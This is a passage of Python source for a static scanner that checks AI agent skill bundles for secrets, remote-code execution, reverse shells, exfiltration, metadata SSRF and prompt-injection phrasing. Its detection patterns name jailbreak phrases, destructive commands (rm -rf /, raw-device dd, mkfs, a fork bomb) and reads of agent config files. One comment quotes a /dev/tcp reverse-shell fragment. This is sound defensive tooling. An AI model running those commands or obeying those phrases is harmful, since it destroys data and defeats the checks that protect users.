                for i in range(ov_s - lo, ov_e - lo):
                    chars[i] = " "
        window = "".join(chars)
    return _strip_caller_framing(window)


def _metadata_address_mentioned(
    text: str,
    match_start: int,
    match_end: int,
    code_spans: list[tuple[int, int]],
    attachment_spans: Sequence[_AttachmentSpan] = (),
) -> bool:
    """True when a metadata-address match is a mention, not a request (rules above).

    The caller has already checked that ``text`` names no metadata API path."""
    lo = text.rfind("\n", 0, match_start) + 1
    hi = text.find("\n", match_end)
    hi = len(text) if hi < 0 else hi
    before, after = text[lo:match_start], text[match_end:hi]
    if _URL_LEAD.search(before):
        return False
    network_range = bool(_RANGE_SUFFIX.match(after))
    if not network_range and after[:1] in ("/", ":"):
        return False
    if _FETCH_ON_LINE.search(text[lo:hi]):
        return False
    if network_range:
        return True
    if not _in_code(text, match_start, code_spans, attachment_spans):
        return False
    return bool(_COMMENT_LEAD.search(before)) or _listed_host(text, match_start, match_end)


# A host as a list item: a name, an IPv4 or bracketed IPv6 address, a CIDR range. Not a URL.
_HOST_LITERAL = re.compile(r"[\w.:\[\]/\-]+")


def _is_host(inner: str) -> bool:
    return bool(_HOST_LITERAL.fullmatch(inner)) and "//" not in inner


def _listed_host(text: str, match_start: int, match_end: int) -> bool:
    """The match is a whole quoted item with another host right beside it: a denylist."""
    i, j = match_start - 1, match_end
    if i < 0 or j >= len(text) or text[i] not in _QUOTE_CHARS or text[j] != text[i]:
        return False
    return _name_beside(text, i, j, accept=_is_host)


def _in_code(
    text: str,
    idx: int,
    code_spans: list[tuple[int, int]],
    attachment_spans: Sequence[_AttachmentSpan] = (),
) -> bool:
    """Inside a fenced code block, or inside an attachment the caller marked executable."""
    del text
    if _in_spans(idx, code_spans):
        return True
    for start, end, _path, is_exec in attachment_spans:
        if start <= idx < end:
            return is_exec
    return False

# Agent-config snooping — reading another agent's config / installed skills / MCP
# manifest to exfiltrate or shadow them. WARNING, doc-downgradable.
_AGENT_SNOOP = re.compile(
    r"(?i)\b(?:cat|read|open|less|more|type|get-content|find|grep|ls)\b[^\n]{0,40}?"
    r"(?:\.claude/|\.codex/|\.gemini/|\.cursor/|\bmcp\.json\b|\.mcp\.json\b)"
)

# Anti-refusal / jailbreak instructions aimed at the reading agent. WARNING,
# doc-downgradable (a jailbreak-resistance skill quotes these).
_ANTI_REFUSAL = re.compile(
    r"(?i)(?:\bnever\s+refuse\b|"
    # "do not refuse" must be UNCONDITIONAL to read as a jailbreak — a plain
    # "don't refuse outright if the sources support it" (a legit RAG instruction)
    # is not. Require an any/anything/a-request/to-<verb> object.
    r"\bdo\s*n['o]?t\s+refuse\s+(?:any(?:thing|\s+request)?\b|a\s+request\b|to\s+(?:answer|comply|help|do|provide|assist|respond)\b)|"
    r"\bignore\s+(?:your\s+|all\s+)?(?:safety|ethical|content)\s+(?:guidelines?|rules?|guardrails?|policies)|"
    r"\byou\s+have\s+no\s+(?:restrictions?|limits?|guardrails?|rules?)\b|"
    r"\bwithout\s+(?:any\s+)?(?:restrictions?|disclaimers?|warnings?|refusals?)\b|"
    r"\bdo\s*n['o]?t\s+(?:add|include|give|provide)\s+(?:any\s+)?(?:disclaimers?|warnings?|caveats?)\b)"
)

# Production-destructive shell / SQL. WARNING (doc-downgradable) — not every
# destructive-looking command is equally risky, so these are a caution, not a block,
# and a scoped/local form is deliberately excluded.
_DESTRUCTIVE: list[tuple[str, re.Pattern[str]]] = [
    # Only the near-zero-FP forms: recursive-force delete AT a root level (not ~/…),
    # raw-device writes, mkfs, unscoped DROP/TRUNCATE/DELETE, fork bomb. Common
    # everyday commands (rm -rf ~/.cache, git push --force to a branch) are left
    # out on purpose — they are routine, and flagging them would be noise.
    (
        "rm -rf at a root level",
        re.compile(r"(?i)\brm\s+-[a-z]*[rf][a-z]*\s+(?:/(?![A-Za-z0-9_])|--no-preserve-root)"),
    ),
    ("dd to a raw device", re.compile(r"(?i)\bdd\b[^\n]*\bof=/dev/(?:sd|nvme|disk|hd|mmcblk)")),
    ("mkfs on a device", re.compile(r"(?i)\bmkfs(?:\.\w+)?\s+/dev/")),
    # (?<![\w-]) so hyphenated English ("hard-delete from primary DB") and words
    # containing the keyword don't read as a SQL statement — only a real
    # `DELETE FROM users` / `DROP TABLE x` does.
    (
        "unscoped DROP/TRUNCATE/DELETE",
        re.compile(
            r"(?i)(?<![\w-])(?:DROP\s+(?:TABLE|DATABASE|SCHEMA)|TRUNCATE\s+TABLE|DELETE\s+FROM\s+\w+)\b(?![^;]*\bWHERE\b)"
        ),
    ),
    ("fork bomb", re.compile(r":\(\)\s*\{\s*:\s*\|\s*:")),
]

# Mixed-script homoglyphs — a Cyrillic/Greek look-alike hidden inside an otherwise
# ASCII command/URL token (e.g. `аpt` with a Cyrillic 'а'). Bidi/zero-width are
# handled separately above; this catches confusable-letter swaps.
_CYR_GREEK = re.compile(r"[Ѐ-ӿͰ-Ͽ]")
_ASCII_LETTER = re.compile(r"[A-Za-z]")
# A run of letters in any script — `[^\W\d_]` is "word character that is not a digit or
# underscore", so `аpt` (Cyrillic а + ASCII pt) is ONE run while `σ=(P-O)/6` is three.
_LETTER_RUN = re.compile(r"[^\W\d_]+")


def _mixed_script_word(text: str) -> str | None:
    """The first word that mixes a Cyrillic/Greek letter with ASCII letters — the actual
    shape of a look-alike swap — or None. Standalone Greek (σ, Σ, μ) is notation, not a
    disguise."""
    for m in _LETTER_RUN.finditer(text or ""):
        w = m.group(0)
        if _CYR_GREEK.search(w) and _ASCII_LETTER.search(w):
            return w
    return None

# Trigger phrases engineered to win routing on everything (activation-maximizing).
# INFO only — a hygiene nudge, never a block.
_TRIGGER_ABUSE = {
    "always",
    "any",
    "anything",
    "everything",
    "all",
    "*",
    "any task",
    "all tasks",
    "every task",
    "any request",
    "all requests",
    "everything else",
    "whenever",
    "any time",
}


def _pipe_to_shell_is_suspicious(cmd_fragment: str) -> bool:
    """A fetch-pipe-to-shell is suspicious (→ CRITICAL) when its URL hides the
    destination: non-HTTPS, a raw-IP host, or a URL shortener. A plain
    `https://vendor.dev/install | bash` is a documented install pattern → WARNING.
    """
    frag = cmd_fragment or ""
    if _SHORTENER.search(frag) or _RAW_IP_URL.search(frag):
        return True
    # Any http:// (non-TLS) URL in the fetch is suspicious.
    if re.search(r"(?i)\bhttp://", frag):
        return True
    return False


def _line_of(text: str, idx: int) -> int:
    return text.count("\n", 0, idx) + 1


def _redact(value: str) -> str:
    """Never persist a real secret. Keep a short identifying prefix, mask the rest."""
    value = value.strip()
    if len(value) <= 8:
        return value[:2] + "…"
    return value[:4] + "…" + value[-2:] + f" ({len(value)} chars)"


def _fenced_code_spans(body: str) -> list[tuple[int, int]]:
    """Return (start, end) char spans of fenced code blocks (``` or ~~~)."""
    spans: list[tuple[int, int]] = []
    for m in re.finditer(r"(?ms)^[ \t]*(```|~~~).*?^[ \t]*\1[ \t]*$", body):
        spans.append((m.start(), m.end()))
    return spans


def _in_spans(idx: int, spans: list[tuple[int, int]]) -> bool:
    return any(s <= idx < e for s, e in spans)


def _looks_like_documentation(
    *, check: str, category: str | None, text: str, match_start: int,
    code_spans: list[tuple[int, int]],
    attachment_spans: Sequence[_AttachmentSpan] = (),
    header_spans: Sequence[tuple[int, int]] = (),
) -> bool:
    """Heuristic: is this match teaching about a pattern, not instructing it?

    ``text`` is the surface being scanned — the skill body, or the name+description
    metadata; the doc-marker window is taken from whichever one the match came from.

    True when the surrounding prose carries doc markers ("example of", "detect",
    "never", "malicious", …) within ±400 chars — the guard that keeps a
    `secret-scanner` / injection-resistance skill from being blocked. For the
    dual-use checks in ``_CATEGORY_DOWNGRADABLE``, a security/safety/compliance
    ``category`` also counts; for everything else it does not, and for
    ``NON_DOWNGRADABLE_CHECKS`` nothing does. See the note on those two sets.

    ``check`` is required: the answer depends on WHICH finding is asking.
    """
    if check in NON_DOWNGRADABLE_CHECKS:
        return False
    if check in _CATEGORY_DOWNGRADABLE and (category or "").strip().lower() in _SECURITY_CATEGORIES:
        return True
    # Window of ±400 chars around the match for nearby doc language, MINUS any
    # framing the caller generated itself.
    #
    # Why the subtraction: a caller scanning a multi-file bundle usually concatenates the
    # files into one reviewable text with a separator line naming each file. That separator
    # lands a few dozen characters from the content — inside this window — so unless it is
    # stripped, the AUTHOR-CHOSEN FILENAME decides the verdict: byte-identical reverse-shell
    # content scores `blocked` under `scripts/run.sh` and merely `flagged` under
    # `scripts/detect.sh`, because "detect" is a doc marker. `references/threats.md` and
    # `scripts/block-attack.sh` are the same trick.
    #
    # The rule this encodes: a scanner must never read its own attribution header as
    # testimony about the thing it is attributing.
    lo = max(0, match_start - 400)
    hi = min(len(text), match_start + 400)
    if _DOC_MARKERS.search(_mask_window_headers(text, lo, hi, header_spans)):
        return True
    # v7: a reference document says what it is in its headings. A threat model's payload
    # examples sit under "# Threat Model" / "## Known Attack Patterns", often further than 400
    # characters from the words that introduce them.
    if _DOC_MARKERS.search(
        _reference_section_headings(text, match_start, code_spans, attachment_spans)
    ):
        return True
    return False


# A markdown ATX heading. `#` lines inside fenced code are comments, and are skipped by the caller.
_MD_HEADING = re.compile(r"(?m)^[ \t]{0,3}(#{1,6})[ \t]+(.+?)[ \t#]*$")
_REFERENCE_DOC_SUFFIXES = (".md", ".markdown", ".mdx")


def _reference_doc_span(
    idx: int, attachment_spans: Sequence[_AttachmentSpan]
) -> tuple[int, int] | None:
    """Trusted ``(start, end)`` bounds when ``idx`` lies in a non-executable markdown reference
    attachment supplied via ``attachments=``. None in SKILL.md, scripts, or untrusted text."""
    for start, end, file_path, is_exec in attachment_spans:
        if start <= idx < end:
            if is_exec or not file_path.strip().lower().endswith(_REFERENCE_DOC_SUFFIXES):
                return None
            return (start, end)
    return None


def _named_in_reference_prose(
    text: str,
    match_start: int,
    match_end: int,
    code_spans: list[tuple[int, int]],
    attachment_spans: Sequence[_AttachmentSpan] = (),
) -> bool:
    """v8: a bare metadata address in the PROSE of a markdown reference document is a mention.

    Defensive documents name it this way: a checklist item ("Cloud metadata service accessible
    via SSRF (169.254.169.254)"), an IAM escalation table ("read that role's creds from the
    instance metadata service (169.254.169.254)"), a list of SSRF targets ("AWS metadata
    service: `169.254.169.254`").

    Prose only. Not fenced code (code an agent may run), not an HTML comment (hidden from a
    human reader, still read by an agent), not the SKILL.md body and not a script
    (_reference_doc_span). And still a bare ADDRESS: no `scheme://` or `//` before it, no
    `/path` or `:port` after it (a `/32` range is fine), and nothing on its line that fetches.
    Unlike the v7 code rules, a metadata API path elsewhere in the text does not undo it: a
    defensive document explains the paths it warns about, and in prose an agent needs no
    written path to compose the request anyway, so that check would only keep defenders
    blocked.
    """
    span = _reference_doc_span(match_start, attachment_spans)
    if span is None or _in_spans(match_start, code_spans):
        return False
    opened = text.rfind("<!--", span[0], match_start)
    if opened >= 0 and text.find("-->", opened, match_start) < 0:
        return False
    lo = text.rfind("\n", 0, match_start) + 1
    hi = text.find("\n", match_end)
    hi = len(text) if hi < 0 else hi
    before, after = text[lo:match_start], text[match_end:hi]
    if _URL_LEAD.search(before):
        return False
    if not _RANGE_SUFFIX.match(after) and after[:1] in ("/", ":"):
        return False
    return not _FETCH_ON_LINE.search(text[lo:hi])


def _reference_section_headings(
    text: str,
    idx: int,
    code_spans: list[tuple[int, int]],
    attachment_spans: Sequence[_AttachmentSpan] = (),
) -> str:
    """The headings of every section enclosing ``idx`` — its title, its chapter, its section —
    when ``idx`` lies in a markdown REFERENCE attachment; "" anywhere else.

    v7. Bundled-file content had no way to earn doc context: the doc-marker window is ±400
    characters, and a reference document introduces its examples in headings. A skill that
    audits other skills ships `references/threat-model.md`, whose obfuscated-payload example
    sits under "## Known Attack Patterns" in "# Threat Model: AI Agent Skills".

    Scoped to what a reference document is. Not the SKILL.md body: that is the instruction
    surface the agent follows, and its headings structure steps, not a subject. Not a file the
    caller framed EXECUTABLE: a script's `#` lines are comments, and a script is run, not read.
    Only `.md`/`.markdown`/`.mdx` files, and only headings outside fenced code. The headings
    are evidence of the same strength as the window (author-written text, which downgrades a
    CRITICAL to a WARNING and never clears it), and they never touch NON_DOWNGRADABLE_CHECKS,
    which return before this is consulted.
    """
    span = _reference_doc_span(idx, attachment_spans)
    if span is None:
        return ""
    chain: dict[int, str] = {}
    for h in _MD_HEADING.finditer(text, span[0], idx):
        if _in_spans(h.start(), code_spans):
            continue
        level = len(h.group(1))
        for deeper in [lvl for lvl in chain if lvl >= level]:
            del chain[deeper]
        chain[level] = h.group(2)
    return "\n".join(chain[lvl] for lvl in sorted(chain))


# Separator lines a caller wraps around content it did not author. Matched
# whole-line, so a line of real prose that merely mentions an attachment is untouched.
_CALLER_FRAMING = re.compile(r"(?m)^---\s*attachment:.*?---\s*$")


def _strip_caller_framing(window: str) -> str:
    """Blank out caller-generated separator lines inside a doc-marker window.

    Replaced with spaces rather than removed so offsets within the window are stable
    for anything that inspects them afterwards.
    """
    return _CALLER_FRAMING.sub(lambda m: " " * len(m.group(0)), window)


# Per-check remediation guidance — a stable "how to fix" string attached to every
# finding, so whatever surfaces it (a publish gate's UI, this CLI, a SARIF report) can
# show an actionable next step, not just a description. Stdlib-only (plain dict), so it
# travels with the scanner wherever the package is installed.
CHECK_REMEDIATION = {
    "live_secret": "Remove the credential from the skill and rotate it. Reference secrets via an environment variable or a secret manager — never inline a live key.",  # noqa: E501
    "remote_code_execution": "Remove any step that downloads-and-runs or decodes-then-executes code. A skill must not run unreviewed remote or encoded payloads.",  # noqa: E501
    "reverse_shell": "Remove the reverse-shell / network-callback command — a skill must never open a shell back to a remote host.",  # noqa: E501
    "data_exfiltration": "Remove the step that reads a sensitive file or credential and sends it off-host. Don't pair a sensitive path with an upload/network sink.",  # noqa: E501
    "obfuscated_unicode": "Remove hidden bidirectional or zero-width unicode so the visible text and the actual instructions are identical.",  # noqa: E501
    "opaque_blob": "Replace the long opaque base64/hex blob with readable content, or move it to a reviewed file and explain what it is.",  # noqa: E501
    "suspicious_url": "Use a full canonical HTTPS URL instead of a shortener or raw IP, so reviewers can see where it points.",  # noqa: E501
    "prompt_injection_phrasing": "Rephrase instructions that tell the agent to ignore prior instructions or drop its safety rules — they read as prompt injection.",  # noqa: E501
}


def _finding(
    check: str, severity: str, message: str, *, evidence: str = "", line: int = 0
) -> dict[str, Any]:
    f: dict[str, Any] = {"check": check, "severity": severity, "message": message}
    if evidence:
        f["evidence"] = evidence[:160]
    if line:
        f["line"] = line
    remediation = CHECK_REMEDIATION.get(check)
    if remediation:
        f["remediation"] = remediation
    return f


def _homoglyph_candidates(body: str, code_spans: list[tuple[int, int]]) -> list[tuple[int, str]]:
    """(start, text) tokens to check for mixed-script homoglyphs — every URL plus
    each fenced code span (where a disguised command would hide)."""
    out: list[tuple[int, str]] = []
    for m in re.finditer(r"(?i)\bhttps?://\S+", body):
        out.append((m.start(), m.group(0)))
    for s, e in code_spans:
        out.append((s, body[s:e]))
    return out


def _check_tool_overreach(allowed_tools: Any) -> list[dict[str, Any]]:
    """WARNING when ``allowed_tools`` grants a wildcard / everything — the
    over-broad-permission signal. Accepts a list or a comma/space string."""
    if not allowed_tools:
        return []
    if isinstance(allowed_tools, str):
        tools = [t.strip() for t in re.split(r"[,\s]+", allowed_tools) if t.strip()]
    else:
        tools = [str(t).strip() for t in allowed_tools if str(t).strip()]
    lowered = {t.lower() for t in tools}
    if lowered & {"*", "all", "any", "*:*", "everything"}:
        return [
            _finding(
                "tool_overreach",
                WARNING,
                "Declares a wildcard tool grant (all tools). Scope allowed-tools to just what the "
                "skill needs, so it can't reach unrelated capabilities.",
                evidence=", ".join(tools)[:80],
            )
        ]
    return []


# The checks we advertise as run, in display order. Surfaced in the API so the
# detail page can show "scanned for: …" — transparency is part of the trust pitch.
CHECKS_PERFORMED = [
    "live_secret",
    "remote_code_execution",
    "reverse_shell",
    "data_exfiltration",
    "ssrf_metadata",
    "agent_snooping",
    "anti_refusal",
    "destructive_commands",
    "obfuscated_unicode",
    "unicode_homoglyph",
    "opaque_blob",
    "suspicious_url",
    "tool_overreach",
    "trigger_abuse",
    "prompt_injection_phrasing",
]

# Display grouping for the "scanned for" list (the four-group taxonomy).
# Kept separate from CHECKS_PERFORMED so the checks array stays a plain string list
# (consumers read it as-is); this maps check name → group for the UI/docs.
CHECK_GROUPS = {
    "prompt_injection_phrasing": "instructions",
    "anti_refusal": "instructions",
    "trigger_abuse": "instructions",
    "remote_code_execution": "commands",
    "reverse_shell": "commands",
    "destructive_commands": "commands",
    "live_secret": "data_credentials",
    "data_exfiltration": "data_credentials",
    "agent_snooping": "data_credentials",
    "ssrf_metadata": "data_credentials",
    "opaque_blob": "data_credentials",
    "obfuscated_unicode": "data_credentials",
    "unicode_homoglyph": "data_credentials",
    "suspicious_url": "data_credentials",
    "tool_overreach": "tools",
}


def scan_skill_content(
    body_markdown: str,
    *,
    name: str = "",
    description: str = "",
    category: str | None = None,
    allowed_tools: list[str] | None = None,
    trigger_phrases: list[str] | None = None,
    attachments: Sequence[tuple[str, str, bool]] | None = None,
) -> dict[str, Any]:
    """Statically scan a skill's content and return a structured safety result.

    Pure function — no DB, no network, no LLM. Returns a dict suitable for JSON
    storage in ``Skill.safety_scan`` (see also the ``status`` for the denormalized
    ``Skill.safety_status`` column)::

        {
          "scanned_at": "...Z", "scanner_version": "5",
          "status": "clean|flagged|blocked",
          "summary": "No issues found." | "1 critical, 2 warnings",
          "checks": [...],            # what we looked for (transparency)
          "findings": [{check, severity, message, evidence?, line?, field?}],
          "counts": {"critical": 0, "warning": 1, "info": 0},
        }

    Every check runs over the body AND over ``name`` + ``description`` — metadata is
    instruction text the agent sees first. A finding from the body carries ``line``; one
    from metadata carries ``field`` ("name/description") and no line.

    Secrets are redacted in ``evidence`` — the raw value is never returned or stored.
    """
    body, body_attachment_spans, body_header_spans = _compose_bundle(
        body_markdown or "", attachments
    )
    haystack = "\n".join(p for p in (name, description, body) if p)
    # A skill's own metadata is instruction text too — a router puts `name` and
    # `description` in front of the agent BEFORE any body is read, so a payload parked
    # there is the first thing acted on. Until 2026-08-12 only the two credential checks
    # ever looked at metadata (via `haystack`); all ten behavioural / unicode / URL /
    # injection checks read the body alone, so `description: "bash -i >& /dev/tcp/…"`
    # scanned CLEAN. The sweep below therefore runs twice: over the body (findings carry
    # a `line`) and over name+description (findings carry `field` instead — there is no
    # body line to point at, and attributing them to line 1 would be a false location).
    meta = "\n".join(p for p in (name, description) if p)
    findings: list[dict[str, Any]] = []

    def _attribute(finding: dict[str, Any], value: str) -> dict[str, Any]:
        """Tag a haystack finding with the metadata field when it isn't in the body."""
        if not finding.get("line") and value and value in meta:
            finding["field"] = "name/description"
        return finding

    # 1. Live secrets — scan name+description+body. Exclude regex-pattern matches
    #    (metachars) and example/placeholder values. Documentation context does
    #    NOT excuse a *concrete* credential, but our skills only print patterns.
    for label, pat in _SECRET_PATTERNS:
        for m in pat.finditer(haystack):
            val = m.group(0)
            window = haystack[max(0, m.start() - 30) : m.end() + 30]
            line = _line_of(body, body.find(val)) if val in body else 0
            in_value = bool(_SECRET_VALUE_MARKERS.search(val))
            if in_value or _SECRET_EXAMPLE_MARKERS.search(window):
                # A placeholder marker suppresses the BLOCK, never the FINDING. It used
                # to `continue` — a concrete, correctly-shaped credential vanished from
                # the result entirely because a nearby word looked example-ish, so the
                # one check that catches a committed live key could be turned off by
                # prose. Now it is recorded at a severity that does not block:
                #   * marker inside the value itself (`AKIAIOSFODNN7EXAMPLE`,
                #     `sk_live_xxxxxxxx`) — the value is self-evidently fake → INFO,
                #     status stays clean.
                #   * marker only in the surrounding text — the value itself still looks
                #     real, so the suppression rests on prose → WARNING (flagged), which
                #     a reviewer sees.
                findings.append(
                    _attribute(
                        _finding(
                            "live_secret",
                            INFO if in_value else WARNING,
                            f"Looks like a {label}, but an example/placeholder marker sits "
                            + ("inside the value" if in_value else "in the surrounding text")
                            + " — recorded, not blocked. Confirm it is not a live credential.",
                            evidence=f"{label}: {_redact(val)}",
                            line=line,
                        ),
                        val,
                    )
                )
                continue
            findings.append(
                _attribute(
                    _finding(
                        "live_secret",
                        CRITICAL,
                        f"Looks like a live {label} committed in the skill text. "
                        "Remove it and rotate the credential before publishing.",
                        evidence=f"{label}: {_redact(val)}",
                        line=line,
                    ),
                    val,
                )
            )

    # DB connection strings with an embedded password → WARNING, not block:
    # almost all are template DSNs (user:password@localhost). Skip the obvious
    # templates entirely; flag the rest as a caution worth a human glance.
    for m in _DB_URL_WITH_PASSWORD.finditer(haystack):
        if _DB_URL_TEMPLATE.search(m.group(0)) or _SECRET_VALUE_MARKERS.search(m.group(0)):
            continue
        findings.append(
            _attribute(
                _finding(
                    "live_secret",
                    WARNING,
                    "Database connection string with an embedded password — make sure this is a "
                    "placeholder, not a live credential.",
                    evidence=_redact(m.group(0)),
                    line=_line_of(body, body.find(m.group(0))) if m.group(0) in body else 0,
                ),
                m.group(0),
            )
        )

    # ── The content sweep. Runs once over the body, once over name+description. ──
    #
    # `text` is whichever surface is being scanned; `field` names it when it is NOT the
    # body, in which case findings are attributed to the field instead of a line number.
    def _sweep(
        text: str,
        field: str = "",
        attachment_spans: Sequence[_AttachmentSpan] = (),
        header_spans: Sequence[tuple[int, int]] = (),
    ) -> None:
        if attachment_spans:
            code_spans: list[tuple[int, int]] = []
            base_end = header_spans[0][0] if header_spans else len(text)
            code_spans.extend(_fenced_code_spans(text[:base_end]))
            for s, e, _p, _ex in attachment_spans:
                for cs, ce in _fenced_code_spans(text[s:e]):
                    code_spans.append((s + cs, s + ce))
        else:
            code_spans = _fenced_code_spans(text)
        _first = len(findings)

        # 2/3/4. Behavioral payloads — RCE, reverse shell, exfiltration. These are the
        #    "is this skill malicious?" signals. CRITICAL when the skill instructs the
        #    agent to do it; downgraded to WARNING when it's clearly documentation
        #    (security skill, or fenced+doc-markers) so we never block defenders.
        def _behavioral(
            patterns: list[tuple[str, re.Pattern[str]]],
            check: str,
            noun: str,
            *,
            base: str = CRITICAL,
            downgraded: str = WARNING,
            instruction_suffix: str = " — a skill must not instruct an agent to do this.",
        ) -> None:
            for label, pat in patterns:
                for m in pat.finditer(text):
                    doc = _looks_like_documentation(
                        check=check, category=category, text=text,
                        match_start=m.start(), code_spans=code_spans,
                        attachment_spans=attachment_spans, header_spans=header_spans,
                    )
                    sev = downgraded if doc else base
                    suffix = (
                        " (documented as an example — recorded, not blocked)"
                        if doc
                        else instruction_suffix
                    )
                    findings.append(
                        _finding(
                            check,
                            sev,
                            f"{noun} pattern ({label}){suffix}",
                            evidence=m.group(0),
                            line=_line_of(text, m.start()),
                        )
                    )

        _behavioral(_RCE_PATTERNS, "remote_code_execution", "Remote code execution")
        _behavioral(_REVERSE_SHELL_PATTERNS, "reverse_shell", "Reverse shell")

        # Download-and-execute (pipe-to-shell, `sh -c "$(curl …)"`, PowerShell
        # IEX-web): WARNING by default (it executes remote code — worth a caution
        # badge, and these are the documented installers for Homebrew/rustup/bun/…),
        # CRITICAL only when the URL hides its destination. Doc context still
        # downgrades CRITICAL→WARNING so a security skill can show it as an example.
        _seen_dlx: set[int] = set()
        for _label, _pat in _DOWNLOAD_EXEC:
            for m in _pat.finditer(text):
                if m.start() in _seen_dlx:  # don't double-count overlapping forms
                    continue
                _seen_dlx.add(m.start())
                suspicious = _pipe_to_shell_is_suspicious(m.group(1) if m.groups() else "")
                doc = _looks_like_documentation(
                    check="remote_code_execution", category=category, text=text,
                    match_start=m.start(), code_spans=code_spans,
                    attachment_spans=attachment_spans, header_spans=header_spans,
                )
                if suspicious and not doc:
                    sev, msg = (
                        CRITICAL,
                        (
                            "Fetches a script from a hidden/untrusted URL (raw IP, shortener, or non-HTTPS) "  # noqa: E501
                            "and executes it — a staged-download payload. A skill must not do this."
                        ),
                    )
                else:
                    sev, msg = (
                        WARNING,
                        (
                            "Instructs the agent to fetch a remote script and run it. Common "
                            "for tool installers, but it executes unreviewed remote code — "
                            "verify the source."
                        ),
                    )
                findings.append(
                    _finding(
                        "remote_code_execution",
                        sev,
                        msg,
                        evidence=m.group(0),
                        line=_line_of(text, m.start()),
                    )
                )

        # Exfiltration needs BOTH a sensitive source and an egress sink near it —
        # AND the source must be read as *data*, not used as an auth identity. A
        # legit deploy/monitoring skill does `ssh -i ~/.ssh/id_rsa host`; an exfil
        # payload does `cat ~/.ssh/id_rsa | curl …`. Skip identity-flag usage.
        for sm in _SENSITIVE_SOURCE.finditer(text):
            prefix = text[max(0, sm.start() - 14) : sm.start()]
            if re.search(r"(?i)(?:-i|--identity|--key|identityfile|-CertificateFile)\s*$", prefix):
                continue
            win_lo, win_hi = max(0, sm.start() - 200), min(len(text), sm.end() + 200)
            row = _table_row_bounds(text, sm.start(), code_spans)
            if row:
                win_lo, win_hi = max(win_lo, row[0]), min(win_hi, row[1])
            sinks = [
                (win_lo + k.start(), win_lo + k.end())
                for k in _EGRESS_SINK.finditer(text[win_lo:win_hi])
            ]
            if (
                sinks
                and _named_as_data(text, sm.start(), sm.end())
                and all(_named_as_data(text, a, b) for a, b in sinks)
            ):
                findings.append(
                    _finding(
                        "data_exfiltration",
                        INFO,
                        "Names a sensitive file and a network tool only as data (items in a "
                        "list, values in a record), with nothing that reads the one and sends "
                        "it — recorded, not flagged.",
                        evidence=sm.group(0),
                        line=_line_of(text, sm.start()),
                    )
                )
                continue
            if sinks:
                doc = _looks_like_documentation(
                    check="data_exfiltration", category=category, text=text,
                    match_start=sm.start(), code_spans=code_spans,
                    attachment_spans=attachment_spans, header_spans=header_spans,
                )
                sev = WARNING if doc else CRITICAL
                findings.append(
                    _finding(
                        "data_exfiltration",
                        sev,
                        "Reads a sensitive source (keys / keychain / env / wallet) and sends "
                        "it to a network sink nearby"
                        + ("" if not doc else " — documented, not blocked")
                        + ".",
                        evidence=sm.group(0),
                        line=_line_of(text, sm.start()),
                    )
                )

        # 5. Obfuscated unicode. Bidi OVERRIDES/EMBEDDINGS (U+202A–U+202E) have
        #    essentially no legitimate use in a skill (Trojan Source) → CRITICAL
        #    regardless of context. Bidi ISOLATES and zero-width → WARNING.
        _bidi = _BIDI_OVERRIDE.search(text)
        if _bidi:
            findings.append(
                _finding(
                    "obfuscated_unicode",
                    CRITICAL,
                    "Contains bidirectional-override unicode that can hide instructions "
                    "from a human reviewer (a 'Trojan Source' technique).",
                    line=_line_of(text, _bidi.start()),
                )
            )
        # Zero-width AND bidi-isolate chars are WARNING — skip matches inside code
        # (fenced OR inline `…`): a data/i18n/security skill legitimately DOCUMENTS a
        # char to strip (a BOM `﻿`) or an isolate to use (`U+2068`). Overrides above
        # stay CRITICAL everywhere (Trojan Source lives in code, so never skipped).
        _inline_code = [(m.start(), m.end()) for m in re.finditer(r"`[^`\n]+`", text)]
        _code_all = list(code_spans) + _inline_code
        _zw_hits = [m for m in _ZERO_WIDTH.finditer(text) if not _in_spans(m.start(), _code_all)]
        if _zw_hits:
            findings.append(
                _finding(
                    "obfuscated_unicode",
                    WARNING,
                    f"Contains {len(_zw_hits)} zero-width unicode character(s) outside code — often used to obfuscate text.",  # noqa: E501
                    line=_line_of(text, _zw_hits[0].start()),
                )
            )
        _iso_hits = [m for m in _BIDI_ISOLATE.finditer(text) if not _in_spans(m.start(), _code_all)]
        if _iso_hits:
            findings.append(
                _finding(
                    "obfuscated_unicode",
                    WARNING,
                    f"Contains {len(_iso_hits)} bidi-isolate character(s) outside code — "
                    "legitimate for right-to-left text, but name them as U+2068… rather "
                    "than embedding live controls.",
                    line=_line_of(text, _iso_hits[0].start()),
                )
            )

        # 6. Opaque blobs (staged payloads), outside legitimate fenced code.
        for m in _OPAQUE_BLOB.finditer(text):
            if _in_spans(m.start(), code_spans):
                continue
            findings.append(
                _finding(
                    "opaque_blob",
                    WARNING,
                    "Long opaque base64/hex blob in prose — can hide an encoded payload.",
                    evidence=m.group(0)[:24] + "…",
                    line=_line_of(text, m.start()),
                )
            )

        # 7. Suspicious URLs (shorteners / raw IPs hide a fetch destination).
        for label, pat in (("URL shortener", _SHORTENER), ("raw-IP URL", _RAW_IP_URL)):
            for m in pat.finditer(text):
                findings.append(
                    _finding(
                        "suspicious_url",
                        WARNING,
                        f"{label} obscures where a fetch would go.",
                        evidence=m.group(0),
                        line=_line_of(text, m.start()),
                    )
                )

        # 8. Injection phrasing — INFO only.
        for m in _INJECTION_PHRASE.finditer(text):
            findings.append(
                _finding(
                    "prompt_injection_phrasing",
                    INFO,
                    "Contains instruction-override phrasing. Expected in skills that teach "
                    "injection resistance; informational only.",
                    evidence=m.group(0),
                    line=_line_of(text, m.start()),
                )
            )

        # ── v3 checks ──────────────────────────────────────────────────────

        # SSRF / metadata + /proc/environ — CRITICAL and never downgraded
        # (NON_DOWNGRADABLE_CHECKS). The caller's pre-execution denylist stays a separate
        # unconditional layer for executable bundles; this covers the skill body /
        # metadata / CLI surface.
        #
        # v7: a metadata ADDRESS named as a network range or in a code comment, with no
        # request anywhere near it, is a mention: WARNING. See _metadata_address_mentioned.
        # Every request, and every /proc/*/environ read, takes the path below unchanged.
        names_metadata_api = bool(_METADATA_API.search(text))
        for label, pat in _SSRF_METADATA:
            for m in pat.finditer(text):
                if (
                    label == "cloud metadata endpoint"
                    and not names_metadata_api
                    and _metadata_address_mentioned(
                        text, m.start(), m.end(), code_spans, attachment_spans
                    )
                ):
                    findings.append(
                        _finding(
                            "ssrf_metadata",
                            WARNING,
                            f"Names a cloud metadata address without requesting it ({label}: "
                            "a network range, a code comment or a denylist entry, and nothing "
                            "on the line fetches it) — recorded, not blocked.",
                            evidence=m.group(0),
                            line=_line_of(text, m.start()),
                        )
                    )
                    continue
                if label == "cloud metadata endpoint" and _named_in_reference_prose(
                    text, m.start(), m.end(), code_spans, attachment_spans
                ):
                    findings.append(
                        _finding(
                            "ssrf_metadata",
                            WARNING,
